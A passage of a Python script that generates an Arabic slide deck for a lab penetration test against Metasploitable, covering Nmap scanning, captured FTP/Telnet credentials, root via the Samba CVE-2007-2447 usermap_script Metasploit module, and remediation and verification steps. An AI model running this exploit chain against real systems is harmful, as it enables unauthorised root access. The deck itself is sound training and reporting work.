    {card("✓", "توافق الثغرة", "OpenVAS أكّد CVE-2007-2447 على المنفذ 445 — NVT 6.0.", "#22d3ee")}
    {card("✓", "توافق الوحدة", "الوحدة تدعم 3.0.20 وتستخدم نفس مسار الحقن.", "#a78bfa")}
  </div>
  {foot()}
'''))

# ================= 15. ROOT EVIDENCE =================
S.append(slide(15, f'''
  <div class="bg-grid"></div><div class="orb orb-a"></div>
  {head("المرحلة 04 · الدليل", "النتيجة: uid=0(root)", "جلسة أوامر عكسية على الهدف — دليل تنفيذ حقيقي وليس محاكاة", 15)}
  <div class="root-wrap">
    <div class="shot root-shot"><img src="file://{ROOT}/evidence/msf_terminal.png" alt="metasploit root session">
      <div class="shot-tag">Metasploit · Command shell session 1</div></div>
    <div class="root-side">
      <div class="root-big"><span>UID</span><b>0</b><small>root</small></div>
      <div class="check-line"><span>✓</span><div><b>id</b><small class="mono">uid=0(root) gid=0(root)</small></div></div>
      <div class="check-line"><span>✓</span><div><b>hostname</b><small class="mono">metasploitable</small></div></div>
      <div class="check-line"><span>✓</span><div><b>/etc/passwd</b><small class="mono">root:x:0:0:root:/root:/bin/bash</small></div></div>
      <div class="check-line"><span>✓</span><div><b>uname -a</b><small class="mono">Linux metasploitable x86_64</small></div></div>
      <div class="callout wide danger"><b>ماذا يعني root؟</b> قراءة كل الملفات، تعديل الخدمات، إنشاء حسابات، وزرع استمرارية — سيطرة كاملة على الهدف.</div>
    </div>
  </div>
  <div class="timeline-mini">
    <div><b>15:12:38</b><span>بدء الجلسة</span></div><div class="tl-line"></div>
    <div><b>&lt; 1 ثانية</b><span>الحقن والاتصال العكسي</span></div><div class="tl-line"></div>
    <div><b>uid=0</b><span>تأكيد الصلاحيات</span></div><div class="tl-line"></div>
    <div><b>Done</b><span>توثيق كامل</span></div>
  </div>
  {foot()}
'''))

# ================= 16. ATTACK CHAIN =================
chain = [
    ("الاستطلاع", "Nmap -p-", "25 منفذًا", "96 ث"),
    ("تحليل الحركة", "Wireshark", "FTP / Telnet", "10.8 ث"),
    ("الثغرة", "CVE-2007-2447", "CVSS 10.0 (NVD)", "—"),
    ("الاستغلال", "usermap_script", "جلسة عكسية", "< 1 ث"),
    ("السيطرة", "uid=0(root)", "root shell", "مؤكد"),
]
chain_html = ""
for i, (t, tool, out, dur) in enumerate(chain):
    chain_html += f'''<div class="chn {'hot' if i==4 else ''}"><span class="chn-n">{i+1:02d}</span><h4>{t}</h4>
      <div class="chn-tool mono">{tool}</div><div class="chn-out">{out}</div><small>{dur}</small></div>'''
    if i < 4:
        chain_html += '<div class="chn-arrow">←</div>'
S.append(slide(16, f'''
  <div class="bg-grid"></div><div class="orb orb-b"></div>
  {head("تحليل المسار", "سلسلة هجوم واحدة… بدون خطوة معقدة", "من أول حزمة إلى جلسة الجذر — كل خطوة مبنية على مخرجات سابقتها", 16)}
  <div class="chain-row">{chain_html}</div>
  <div class="two-col">
    <div class="panel"><h3>ما الذي جعل المسار ممكنًا؟</h3>
      <ul class="ticks">
        <li>خدمات قديمة بلا تحديثات أمنية منذ سنوات.</li>
        <li>بروتوكولات نصية تكشف بيانات الدخول.</li>
        <li>خدمة Samba بإعداد خطير وثغرة معروفة.</li>
        <li>عدم وجود تقسيم شبكي أو مراقبة تمنع الحركة.</li>
      </ul></div>
    <div class="panel"><h3>ما الذي لم نحتج إليه؟</h3>
      <ul class="cross">
        <li>لا ثغرة يوم-صفر.</li>
        <li>لا هندسة اجتماعية أو تصيد.</li>
        <li>لا كلمة مرور مكسورة.</li>
        <li>لا وصول مسبق للشبكة الداخلية.</li>
      </ul>
      <div class="note-box">الخلاصة: سطح هجوم غير مُدار = اختراق شبه مضمون.</div>
    </div>
  </div>
  {foot()}
'''))

# ================= 17. RISK =================
S.append(slide(17, f'''
  <div class="bg-grid"></div><div class="orb orb-a"></div>
  {head("تحليل المخاطر", "ماذا يعني ذلك للأعمال؟", "تقييم الأثر على السرية والسلامة والتوافر — وليس مجرد قائمة ثغرات", 17)}
  <div class="risk-wrap">
    <div class="risk-gauge">
      <div class="gauge-svg">
        <svg viewBox="0 0 300 190" width="300" height="190">
          <defs><linearGradient id="gg" x1="0" x2="1"><stop offset="0" stop-color="#34d399"/><stop offset=".5" stop-color="#fbbf24"/><stop offset="1" stop-color="#fb7185"/></linearGradient></defs>
          <path d="M 40 170 A 110 110 0 0 1 260 170" fill="none" stroke="#16213a" stroke-width="22" stroke-linecap="round"/>
          <path d="M 40 170 A 110 110 0 0 1 259 164" fill="none" stroke="url(#gg)" stroke-width="22" stroke-linecap="round"/>
          <text x="150" y="142" text-anchor="middle" fill="#e8eefc" font-family="Tajawal" font-size="58" font-weight="900">{cvss_max:.1f}</text>
          <text x="150" y="170" text-anchor="middle" fill="#94a3b8" font-family="Tajawal" font-size="14">CVSS — أعلى ثغرة</text>
        </svg>
      </div>
      <div class="verdict">خطورة حرجة</div>
      <p>ثغرة واحدة قابلة للاستغلال عن بُعد بصلاحيات الجذر تجعل تقييم الهدف بالكامل حرجًا.</p>
    </div>
    <div class="cia">
      <div class="cia-card"><div class="cia-head"><span class="cia-ic red">◉</span><b>السرية</b><span class="badge crit">مرتفع</span></div>
        <p>بيانات FTP/Telnet مكشوفة، وroot يسمح بقراءة <span class="mono">/etc/shadow</span> وملفات التكوين وقواعد البيانات.</p></div>
      <div class="cia-card"><div class="cia-head"><span class="cia-ic amber">◈</span><b>السلامة</b><span class="badge high">مرتفع</span></div>
        <p>تنفيذ أوامر كـ root يسمح بتعديل الملفات والخدمات وزرع أدوات استمرارية أو تعطيل النظام.</p></div>
      <div class="cia-card"><div class="cia-head"><span class="cia-ic cyan">▤</span><b>التوافر</b><span class="badge med">متوسط</span></div>
        <p>إمكانية إيقاف الخدمات أو إعادة تشغيل الجهاز — تعطيل كامل لخدمات الهدف.</p></div>
    </div>
    <div class="matrix-box">
      <h3>مصفوفة المخاطر</h3>
      <div class="matrix">
        {''.join(f'<div class="mcell {("hot" if (r+c)>=4 else "")} {("target" if (r==3 and c==0) else "")}" style="--mc:{["#34d399","#fbbf24","#fb923c","#fb7185"][c]}">{"حرج" if (r+c)>=5 else ("مرتفع" if (r+c)>=4 else ("متوسط" if (r+c)>=2 else "منخفض"))}{"<i class=\"mt\">الهدف</i>" if (r==3 and c==3) else ""}</div>' for r in range(4) for c in range(4))}
      </div>
      <div class="mx"><span>الأثر ←</span><span>الاحتمالية ←</span></div>
    </div>
  </div>
  {foot()}
'''))

# ================= 18. RECOMMENDATIONS =================
S.append(slide(18, f'''
  <div class="bg-grid"></div><div class="orb orb-c"></div>
  {head("التوصيات", "خطة المعالجة: أوقف النزيف أولاً", "ترتيب الأولويات حسب الخطورة والأثر — مع إجراء تحقق لكل بند", 18)}
  <div class="rec-cols">
    <div class="rec-col p0"><div class="rec-head"><span>P0</span><div><b>فوري</b><small>أوقف الاستغلال الآن</small></div></div>
      <div class="rec-item"><b>عطّل username map script</b><span>أو رقِّ Samba إلى إصدار مدعوم</span></div>
      <div class="rec-item"><b>استبدل vsftpd 2.3.4</b><span>وأغلق منفذ الباب الخلفي 6200</span></div>
      <div class="rec-item"><b>أغلق bindshell 1524</b><span>وأوقف rsh / rexec / rlogin</span></div>
      <div class="rec-item"><b>قيّد SMB وTelnet</b><span>بجدار حماية أو تعطيل كامل</span></div>
      <div class="rec-check"><b>التحقق:</b> اختفاء 1524/6200 وفشل وحدة Samba.</div>
    </div>
    <div class="rec-col p1"><div class="rec-head"><span>P1</span><div><b>قريب</b><small>قلّل سطح الهجوم</small></div></div>
      <div class="rec-item"><b>استبدل FTP/Telnet</b><span>بـ SSH / SFTP مع مفاتيح</span></div>
      <div class="rec-item"><b>حدّث الخدمات القديمة</b><span>Apache · MySQL · Tomcat · IRC · distccd</span></div>
      <div class="rec-item"><b>قسّم الشبكة</b><span>VLAN وجدار بين الخدمات</span></div>
      <div class="rec-item"><b>أزل الحسابات الافتراضية</b><span>وسياسة كلمات مرور قوية</span></div>
      <div class="rec-check"><b>التحقق:</b> لا USER/PASS ولا Telnet في PCAP جديد.</div>
    </div>
    <div class="rec-col p2"><div class="rec-head"><span>P2</span><div><b>تحسين</b><small>ارفع القدرة على الكشف</small></div></div>
      <div class="rec-item"><b>فعّل IDS/IPS</b><span>تنبيه على SMB الغريب وRCE</span></div>
      <div class="rec-item"><b>مراقبة وتسجيل مركزي</b><span>مع تنبيهات على الأحداث الحرجة</span></div>
      <div class="rec-item"><b>إدارة تحديثات دورية</b><span>دورة شهرية موثقة</span></div>
      <div class="rec-item"><b>اختبار اختراق دوري</b><span>قبل كل إصدار كبير</span></div>
      <div class="rec-check"><b>التحقق:</b> تنبيه IDS عند أي محاولة SMB غير معتادة.</div>
    </div>
  </div>
  <div class="callout wide success"><b>معيار الإغلاق:</b> اختفاء الثغرات الحرجة من OpenVAS وفشل وحدة Samba في الاختبار التالي — وليس مجرد «تم التحديث».</div>
  {foot()}
'''))

# ================= 19. VERIFICATION =================
S.append(slide(19, f'''
  <div class="bg-grid"></div><div class="orb orb-b"></div>
  {head("التحقق", "كيف نتأكد أن الإصلاح نجح؟", "لا يكفي تطبيق الحل — يجب إثبات أنه أغلق المسار فعليًا", 19)}
  <div class="verify-grid">
    <div class="vstep"><span class="vn">01</span><h4>Nmap</h4><p>إعادة مسح المنافذ: يجب اختفاء 1524 و6200 وإغلاق الخدمات غير الضرورية.</p><code dir="ltr">nmap -sS -p- 172.28.0.10</code></div>
    <div class="vstep"><span class="vn">02</span><h4>OpenVAS</h4><p>إعادة الفحص ومقارنة النتائج: صفر ثغرات حرجة، وانخفاض الإجمالي.</p><code dir="ltr">Full and fast · CVSS</code></div>
    <div class="vstep"><span class="vn">03</span><h4>Metasploit</h4><p>إعادة تشغيل وحدة usermap_script — يجب أن تفشل ولا تفتح جلسة.</p><code dir="ltr">use exploit/multi/samba/usermap_script</code></div>
    <div class="vstep"><span class="vn">04</span><h4>Wireshark</h4><p>التقاط جديد: لا USER/PASS ولا أوامر Telnet كنص صريح.</p><code dir="ltr">tshark -i &lt;iface&gt; -Y "ftp || telnet"</code></div>
    <div class="vstep"><span class="vn">05</span><h4>التوثيق</h4><p>تقرير قبل/بعد مع الأدلة وتحديث سجل المخاطر واعتماد الإغلاق.</p><code dir="ltr">before → after report</code></div>
  </div>
  <div class="two-col">
    <div class="panel"><h3>مؤشرات النجاح</h3>
      <ul class="ticks">
        <li>لا جلسة root عبر Samba أو vsftpd.</li>
        <li>تقليل المنافذ المفتوحة إلى الحد الأدنى.</li>
        <li>اختفاء النقل النصي من الحركة.</li>
      </ul></div>
    <div class="panel"><h3>مؤشرات الفشل</h3>
      <ul class="cross">
        <li>بقاء أي منفذ خدمة قديمة مكشوفًا.</li>
        <li>نجاح أي وحدة استغلال سابقة.</li>
        <li>ظهور بيانات دخول في PCAP جديد.</li>
      </ul></div>
  </div>
  {foot()}
'''))

# ================= 20. CONCLUSION =================
S.append(slide(20, f'''
  <div class="bg-grid"></div><div class="orb orb-a"></div><div class="orb orb-c"></div>
  <div class="end-wrap">
    <div class="end-badge">الخلاصة</div>
    <h2>شبكة غير مُدارة…<br><span class="grad">اختراق في دقائق</span></h2>
    <p class="end-lead">أثبت التقييم أن الوصول إلى <b>root</b> لم يتطلب ثغرة معقدة — بل خدمة قديمة واحدة مكشوفة، وبروتوكولًا نصيًا، وغياب مراقبة.</p>
    <div class="lessons">
      <div class="lesson"><span>01</span><b>حدّث الخدمات</b><p>Samba 3.0.20 وvsftpd 2.3.4 كانا كافيين للسيطرة الكاملة.</p></div>
      <div class="lesson"><span>02</span><b>قلّل سطح الهجوم</b><p>25 منفذًا مفتوحًا = 25 فرصة؛ لا خدمة بلا حاجة.</p></div>
      <div class="lesson"><span>03</span><b>لا للنقل النصي</b><p>FTP وTelnet كشفا بيانات الدخول أمام أي مستمع.</p></div>
    </div>
    <div class="deliverables">
      <span>Nmap XML</span><span>PCAP</span><span>OpenVAS Report</span><span>MSF Session</span><span>Final Report</span><span>Presentation</span>
    </div>
    <div class="end-thanks">شكرًا لاستماعكم — أسئلتكم؟</div>
    <div class="end-note">جميع الاختبارات نُفّذت على شبكة معملية معزولة ومصرّح بها. لا تُطبّق على أي شبكة دون تصريح كتابي.</div>
  </div>
  <footer class="cover-foot"><span>CyberLab · 2026</span><span class="foot-line"></span><span>أساسيات الأمن السيبراني</span></footer>
''', "end-slide"))

# ---------- CSS ----------
CSS = r'''
*{box-sizing:border-box;margin:0;padding:0}
html,body{background:#05070f}
body{font-family:'Tajawal',sans-serif;color:#e8eefc;-webkit-font-smoothing:antialiased}
.mono,pre,code{font-family:'DejaVu Sans Mono',monospace}
.mono{direction:ltr;unicode-bidi:isolate}
.grad{background:linear-gradient(110deg,#22d3ee,#a78bfa 55%,#f472b6);-webkit-background-clip:text;background-clip:text;color:transparent}
.green{color:#34d399}.red{color:#fb7185}.cyan{color:#22d3ee}.yellow{color:#fbbf24}.white{color:#fff}.b{font-weight:800}
.slide{position:relative;width:1920px;height:1080px;overflow:hidden;background:#05070f;page-break-after:always}
.bg-grid{position:absolute;inset:0;background-image:linear-gradient(rgba(148,163,184,.05) 1px,transparent 1px),linear-gradient(90deg,rgba(148,163,184,.05) 1px,transparent 1px);background-size:64px 64px;mask-image:radial-gradient(circle at 50% 30%,#000,transparent 82%)}
.orb{position:absolute;border-radius:50%;filter:blur(10px);pointer-events:none}
.orb-a{width:900px;height:900px;right:-300px;top:-380px;background:radial-gradient(circle,rgba(34,211,238,.14),transparent 65%)}
.orb-b{width:900px;height:900px;left:-320px;bottom:-420px;background:radial-gradient(circle,rgba(167,139,250,.13),transparent 65%)}
.orb-c{width:800px;height:800px;left:35%;top:-420px;background:radial-gradient(circle,rgba(244,114,182,.09),transparent 65%)}
.s-head{position:absolute;top:46px;right:88px;left:88px;display:flex;align-items:center;justify-content:space-between;z-index:5}
.s-brand{display:flex;align-items:center;gap:12px;font-weight:800;font-size:22px;letter-spacing:.3px}
.brand-mark{width:38px;height:38px;border-radius:12px;background:linear-gradient(135deg,#22d3ee,#a78bfa);display:grid;place-items:center;color:#04111c;font-size:20px}
.s-phase{font-size:13px;font-weight:700;letter-spacing:2px;color:#67e8f9;text-transform:uppercase;border:1px solid rgba(34,211,238,.25);background:rgba(34,211,238,.06);padding:8px 16px;border-radius:99px}
.s-num{font-family:'DejaVu Sans Mono',monospace;font-size:14px;color:#94a3b8;direction:ltr}
.s-num span{color:#475569}
.s-title-wrap{position:absolute;top:132px;right:88px;left:88px;z-index:4}
.s-title-wrap h2{font-size:62px;font-weight:900;letter-spacing:-.8px;line-height:1.15}
.s-title-wrap p{margin-top:14px;color:#94a3b8;font-size:23px;line-height:1.6}
.s-foot{position:absolute;bottom:34px;right:88px;left:88px;display:flex;align-items:center;gap:22px;color:#475569;font-size:14px;z-index:4}
.s-foot .foot-line{flex:1;height:1px;background:linear-gradient(90deg,rgba(148,163,184,.22),transparent)}
.card{display:flex;gap:18px;padding:26px 28px;border:1px solid rgba(148,163,184,.16);border-radius:20px;background:linear-gradient(180deg,rgba(15,23,42,.78),rgba(11,18,34,.85));position:relative;overflow:hidden}
.card::before{content:"";position:absolute;top:0;right:0;left:0;height:2px;background:linear-gradient(90deg,transparent,var(--ac),transparent);opacity:.5}
.card-ic{width:46px;height:46px;border-radius:13px;flex:none;display:grid;place-items:center;font-size:22px;color:var(--ac);background:color-mix(in srgb,var(--ac) 12%,transparent);border:1px solid color-mix(in srgb,var(--ac) 28%,transparent)}
.card h4{font-size:20px;margin-bottom:6px}
.card p{color:#94a3b8;font-size:15.5px;line-height:1.7}
.three-col{position:absolute;top:790px;right:88px;left:88px;display:grid;grid-template-columns:repeat(3,1fr);gap:22px}
.three-col.tight{top:840px}
.two-col{position:absolute;top:660px;right:88px;left:88px;display:grid;grid-template-columns:1fr 1fr;gap:24px}
.callout{position:absolute;right:88px;left:88px;padding:20px 26px;border-radius:16px;border:1px solid rgba(34,211,238,.28);background:rgba(34,211,238,.06);font-size:18px;line-height:1.7;color:#cbd5e1}
.callout.wide{bottom:120px}
.callout b{color:#fff}
.callout.danger{border-color:rgba(251,113,133,.3);background:rgba(251,113,133,.07)}
.callout.success{border-color:rgba(52,211,153,.3);background:rgba(52,211,153,.07)}
.badge{display:inline-flex;align-items:center;padding:4px 10px;border-radius:7px;font-size:12px;font-weight:800;border:1px solid}
.badge.crit{color:#fecdd3;background:rgba(251,113,133,.12);border-color:rgba(251,113,133,.38)}
.badge.high{color:#fed7aa;background:rgba(251,146,60,.12);border-color:rgba(251,146,60,.38)}
.badge.med{color:#fde68a;background:rgba(251,191,36,.1);border-color:rgba(251,191,36,.32)}
.badge.low{color:#bbf7d0;background:rgba(52,211,153,.1);border-color:rgba(52,211,153,.32)}
.shot{border-radius:16px;overflow:hidden;border:1px solid rgba(148,163,184,.2);background:#0b1020;position:relative;box-shadow:0 30px 70px rgba(0,0,0,.45)}
.shot img{display:block;width:100%;height:100%;object-fit:cover}
.shot-tag{position:absolute;bottom:0;right:0;left:0;padding:22px 18px 12px;background:linear-gradient(0deg,rgba(3,6,12,.92),transparent);font-size:13px;color:#cbd5e1}

/* cover */
.cover-slide .cover{position:absolute;inset:0;display:grid;grid-template-columns:1.02fr .98fr;align-items:center;padding:0 90px}
.cover-copy{position:relative;z-index:3;padding-top:20px}
.cover-kicker{display:inline-flex;align-items:center;gap:10px;padding:9px 18px;border-radius:99px;border:1px solid rgba(34,211,238,.3);background:rgba(34,211,238,.07);color:#67e8f9;font-weight:700;font-size:16px}
.cover-case{width:fit-content;margin-top:16px;padding:8px 16px;border-radius:11px;border:1px solid rgba(251,191,36,.3);background:rgba(251,191,36,.07);color:#fde68a;font-family:'DejaVu Sans Mono',monospace;font-size:15px;font-weight:700;letter-spacing:.2px;direction:ltr;unicode-bidi:isolate}
.live-dot{width:9px;height:9px;border-radius:50%;background:#22d3ee;box-shadow:0 0 0 5px rgba(34,211,238,.12);animation:pulse 2s infinite}
@keyframes pulse{50%{opacity:.45}}
.cover-copy h1{font-size:88px;line-height:1.1;font-weight:900;letter-spacing:-1.5px;margin:26px 0 20px}
.cover-sub{font-size:22px;line-height:1.85;color:#94a3b8;max-width:760px}
.cover-sub b{color:#fff}
.cover-tools{display:flex;gap:10px;flex-wrap:wrap;margin-top:28px}
.cover-tools span{padding:8px 16px;border-radius:10px;border:1px solid rgba(148,163,184,.18);background:rgba(15,23,42,.6);font-size:14px;font-weight:700;color:#cbd5e1}
.cover-stats{display:flex;gap:46px;margin-top:44px}
.cover-stats b{display:block;font-size:40px;font-weight:900;letter-spacing:-1px;color:#fff;line-height:1}
.cover-stats span{display:block;font-size:13px;color:#64748b;margin-top:8px}
.cover-visual{position:relative;height:820px;display:grid;place-items:center}
.radar{position:relative;width:680px;height:680px;border-radius:50%;background:radial-gradient(circle,rgba(34,211,238,.06),transparent 70%)}
.ring{position:absolute;border-radius:50%;border:1px solid rgba(34,211,238,.17)}
.ring.r1{inset:0}.ring.r2{inset:12%}.ring.r3{inset:25%}
.cross::before,.cross::after{content:"";position:absolute;background:rgba(34,211,238,.13)}
.cross::before{left:50%;top:5%;bottom:5%;width:1px}
.cross::after{top:50%;left:5%;right:5%;height:1px}
.sweep{position:absolute;inset:0;border-radius:50%;background:conic-gradient(from 0deg,rgba(34,211,238,0) 0deg,rgba(34,211,238,0) 295deg,rgba(34,211,238,.3) 355deg,rgba(34,211,238,.62) 360deg);mask:radial-gradient(circle,transparent 12%,#000 13%);animation:sweep 6s linear infinite}
@keyframes sweep{to{transform:rotate(360deg)}}
.core{position:absolute;inset:38%;border-radius:50%;border:1px solid rgba(34,211,238,.4);background:radial-gradient(circle,rgba(34,211,238,.3),rgba(34,211,238,.02) 70%);box-shadow:0 0 70px rgba(34,211,238,.3) inset}
.blip{position:absolute;width:11px;height:11px;border-radius:50%;background:#22d3ee;box-shadow:0 0 0 6px rgba(34,211,238,.12),0 0 24px #22d3ee}
.blip.red{background:#fb7185;box-shadow:0 0 0 6px rgba(251,113,133,.12),0 0 24px #fb7185}
.lbl{position:absolute;font-family:'DejaVu Sans Mono',monospace;font-size:13px;color:#a5f3fc;background:rgba(5,7,15,.78);border:1px solid rgba(34,211,238,.28);padding:4px 9px;border-radius:7px}
.fcard{position:absolute;display:flex;align-items:center;gap:12px;padding:14px 20px;border-radius:16px;border:1px solid rgba(148,163,184,.2);background:rgba(11,18,34,.88);backdrop-filter:blur(12px);box-shadow:0 24px 60px rgba(0,0,0,.45);animation:float 7s ease-in-out infinite}
@keyframes float{50%{transform:translateY(-12px)}}
.fcard small{display:block;font-size:12px;color:#94a3b8}
.fcard b{font-size:18px;letter-spacing:.3px}
.fc-ic{width:40px;height:40px;border-radius:12px;display:grid;place-items:center;font-size:16px}
.fc-ic.red{background:rgba(251,113,133,.12);color:#fb7185}
.fc-ic.green{background:rgba(52,211,153,.12);color:#34d399}
.fc-ic.cyan{background:rgba(34,211,238,.12);color:#22d3ee}
.f1{top:70px;right:0}.f2{bottom:150px;left:-30px;animation-delay:1.2s}.f3{bottom:30px;right:40px;animation-delay:.6s}
.cover-foot{position:absolute;bottom:42px;right:90px;left:90px;display:flex;align-items:center;gap:22px;color:#475569;font-size:15px}
.cover-foot .foot-line{flex:1;height:1px;background:linear-gradient(90deg,rgba(148,163,184,.2),transparent)}

/* workflow */
.phase-row{position:absolute;top:340px;right:80px;left:80px;display:flex;align-items:stretch;gap:0}
.phase{flex:1;position:relative;padding:26px 22px;border:1px solid rgba(148,163,184,.16);border-radius:18px;background:rgba(11,18,34,.6);text-align:center;min-height:290px}
.phase::before{content:"";position:absolute;top:0;right:25%;left:25%;height:3px;border-radius:4px;background:var(--ac);box-shadow:0 0 20px var(--ac)}
.phase-num{font-family:'DejaVu Sans Mono',monospace;font-size:12px;color:var(--ac);letter-spacing:2px}
.phase-ic{width:64px;height:64px;margin:14px auto 12px;border-radius:20px;display:grid;place-items:center;font-size:28px;color:var(--ac);border:1px solid color-mix(in srgb,var(--ac) 30%,transparent);background:color-mix(in srgb,var(--ac) 10%,transparent)}
.phase h3{font-size:21px;margin-bottom:6px}
.phase-tool{font-family:'DejaVu Sans Mono',monospace;font-size:13px;color:var(--ac);margin-bottom:10px}
.phase p{font-size:13.5px;color:#94a3b8;line-height:1.6}
.phase-arrow{width:38px;display:grid;place-items:center;color:#22d3ee;font-size:22px;flex:none}
.phase-row ~ .three-col{top:700px}
.phase-row ~ .callout.wide{bottom:130px}

/* tools */
.tools-grid{position:absolute;top:320px;right:88px;left:88px;display:grid;grid-template-columns:repeat(4,1fr);gap:18px}
.tool{padding:22px;border-radius:16px;border:1px solid rgba(148,163,184,.16);background:rgba(11,18,34,.62);position:relative;overflow:hidden;min-height:190px}
.tool::before{content:"";position:absolute;top:0;right:0;bottom:0;width:3px;background:var(--ac)}
.tool-head{display:flex;align-items:center;gap:9px;font-size:17px;margin-bottom:12px}
.tool-dot{width:8px;height:8px;border-radius:50%;background:var(--ac);box-shadow:0 0 12px var(--ac)}
.tool-ver{font-size:14px;color:#a5f3fc;margin-bottom:8px}
.tool-role{font-size:13px;color:#94a3b8}
.tool-ok{position:absolute;bottom:18px;right:22px;font-size:11.5px;color:#34d399;font-weight:700}
.tool-strip{position:absolute;bottom:118px;right:88px;left:88px;display:flex;align-items:center;justify-content:space-between;padding:24px 34px;border-radius:16px;border:1px solid rgba(52,211,153,.25);background:rgba(52,211,153,.05)}
.tool-strip div span{display:block;font-size:12px;color:#64748b;margin-bottom:4px}
.tool-strip div b{font-size:17px;font-weight:800}
.tool-strip .vline{width:1px;height:38px;background:rgba(148,163,184,.16)}

/* nmap */
.cmd-block{position:absolute;top:310px;right:88px;left:88px;border-radius:18px;overflow:hidden;border:1px solid rgba(148,163,184,.2);background:#0b1020;box-shadow:0 30px 80px rgba(0,0,0,.5)}
.cmd-bar{height:48px;display:flex;align-items:center;gap:16px;padding:0 20px;background:linear-gradient(180deg,#111a2e,#0d1424);border-bottom:1px solid rgba(148,163,184,.14);color:#64748b;font-size:13px}
.dots{display:flex;gap:7px}.dots i{width:11px;height:11px;border-radius:50%;background:#ff5f57}.dots i:nth-child(2){background:#febc2e}.dots i:nth-child(3){background:#28c840}
.cmd-badge{margin-right:auto;font-family:'DejaVu Sans Mono',monospace;font-size:10.5px;color:#67e8f9;border:1px solid rgba(34,211,238,.25);padding:3px 9px;border-radius:99px}
.cmd-line{padding:22px 28px 10px;font-family:'DejaVu Sans Mono',monospace;font-size:22px;color:#e2e8f0}
.cmd-line .prompt{color:#22d3ee;margin-left:10px}
.cmd-out{padding:0 28px 22px;font-family:'DejaVu Sans Mono',monospace;font-size:15px;color:#64748b;line-height:1.7}
.stat-row{position:absolute;top:555px;right:88px;left:88px;display:grid;grid-template-columns:repeat(4,1fr);gap:18px}
.stat{padding:20px 24px;border-radius:15px;border:1px solid rgba(148,163,184,.16);background:rgba(11,18,34,.6)}
.stat.hot{border-color:rgba(251,113,133,.3);background:rgba(251,113,133,.05)}
.stat span{display:block;font-size:13px;color:#94a3b8}
.stat b{display:block;font-size:38px;font-weight:900;margin:6px 0 2px;letter-spacing:-.5px}
.stat b em{font-size:16px;color:#94a3b8;font-style:normal;margin-right:4px}
.stat small{font-size:11.5px;color:#64748b}

/* nmap results */
.nmap-wrap{position:absolute;top:300px;right:88px;left:88px;display:grid;grid-template-columns:1.35fr .65fr;gap:24px;height:620px}
.nmap-shot{height:620px}
.nmap-shot img{object-fit:cover;object-position:top right}
.nmap-side{display:flex;flex-direction:column;gap:14px}
.cats{display:grid;grid-template-columns:1fr 1fr;gap:10px}
.cat{display:flex;align-items:center;gap:9px;padding:12px 14px;border:1px solid rgba(148,163,184,.14);border-radius:11px;background:rgba(15,23,42,.5);font-size:13px}
.cat b{font-weight:700}.cat span:last-child{margin-right:auto;font-family:'DejaVu Sans Mono',monospace;color:#fff;font-weight:700}
.cat-sw{width:9px;height:9px;border-radius:3px}
.mini-list{display:flex;flex-direction:column;gap:8px;border:1px solid rgba(148,163,184,.14);border-radius:14px;padding:12px;background:rgba(11,18,34,.5)}
.mini-row{display:flex;align-items:center;gap:9px;font-size:12.5px;color:#cbd5e1}
.mini-row b{color:#a5f3fc;font-size:12px;min-width:66px}
.note-box{padding:14px 16px;border-radius:12px;border:1px dashed rgba(148,163,184,.22);color:#94a3b8;font-size:12.5px;line-height:1.7}

/* danger */
.dang-grid{position:absolute;top:300px;right:88px;left:88px;display:grid;grid-template-columns:repeat(3,1fr);gap:18px}
.dang{padding:24px;border-radius:16px;border:1px solid rgba(251,113,133,.22);background:linear-gradient(180deg,rgba(251,113,133,.07),rgba(11,18,34,.7));position:relative;overflow:hidden;min-height:210px}
.dang::before{content:"";position:absolute;top:0;right:0;bottom:0;width:3px;background:#fb7185}
.dang.high{border-color:rgba(251,146,60,.24);background:linear-gradient(180deg,rgba(251,146,60,.06),rgba(11,18,34,.7))}
.dang.high::before{background:#fb923c}
.dang-top{display:flex;justify-content:space-between;align-items:center;margin-bottom:10px}
.dang-top b{font-size:14px;color:#a5f3fc}
.dang h4{font-size:21px;margin-bottom:3px}
.dang-cve{font-size:12px;color:#fb7185;margin-bottom:9px}
.dang p{font-size:13px;color:#94a3b8;line-height:1.7}

/* pcap */
.pcap-wrap{position:absolute;top:300px;right:88px;left:88px;display:grid;grid-template-columns:1fr 1fr;gap:40px;height:430px}
.pcap-chart{display:flex;align-items:center;gap:40px}
.legs{display:flex;flex-direction:column;gap:14px;flex:1;max-width:310px}
.leg{display:flex;align-items:center;gap:10px;font-size:15px;color:#94a3b8}
.leg span{width:11px;height:11px;border-radius:3px}
.leg b{font-weight:700;color:#cbd5e1}.leg em{font-style:normal;font-family:'DejaVu Sans Mono',monospace;color:#fff;margin-right:4px}
.pcap-side{display:flex;flex-direction:column;gap:18px}
.stat-grid{display:grid;grid-template-columns:1fr 1fr;gap:14px}
.pcap-wrap ~ .three-col{top:760px}
.pcap-side .callout{position:static;font-size:14px}
.pcap-side .callout .mono{font-size:12.5px;color:#67e8f9}

/* evidence */
.ev-wrap{position:absolute;top:300px;right:88px;left:88px;display:grid;grid-template-columns:1.45fr .55fr;gap:24px;height:480px}
.ev-shot{height:480px}
.ev-shot img{object-fit:cover;object-position:top right}
.ev-side{display:flex;flex-direction:column;gap:14px}
.cred{border:1px solid rgba(251,113,133,.28);border-radius:14px;background:rgba(251,113,133,.06);padding:16px 18px}
.cred.telnet{border-color:rgba(251,146,60,.28);background:rgba(251,146,60,.05)}
.cred-head{display:flex;justify-content:space-between;align-items:center;font-weight:800;font-size:15px;margin-bottom:10px}
.cred-line{font-family:'DejaVu Sans Mono',monospace;font-size:14px;color:#e2e8f0;padding:5px 0;border-bottom:1px dashed rgba(148,163,184,.14)}
.cred-line b{color:#fb7185;margin-left:10px}
.cred-note{font-size:11px;color:#64748b;margin-top:8px}
.ev-side .callout{position:static;font-size:13.5px}
.shot-strip{position:absolute;top:815px;right:88px;left:88px;display:grid;grid-template-columns:.6fr 1.4fr;gap:26px;align-items:center}
.shot.small{height:185px}
.shot.small img{object-fit:cover;object-position:top right}
.strip-text b{font-size:20px}
.strip-text p{font-size:14.5px;color:#94a3b8;line-height:1.8;margin-top:7px}

/* openvas */
.ov-wrap{position:absolute;top:300px;right:88px;left:88px;display:grid;grid-template-columns:1.25fr .75fr;gap:24px;height:520px}
.ov-shot{height:520px}
.ov-shot img{object-fit:cover;object-position:top right}
.ov-side{display:flex;flex-direction:column;gap:16px}
.pipe{display:flex;flex-direction:column;gap:0;border:1px solid rgba(148,163,184,.15);border-radius:14px;padding:14px 16px;background:rgba(11,18,34,.5)}
.pipe-step{display:flex;gap:13px;align-items:flex-start;position:relative;padding:9px 0}
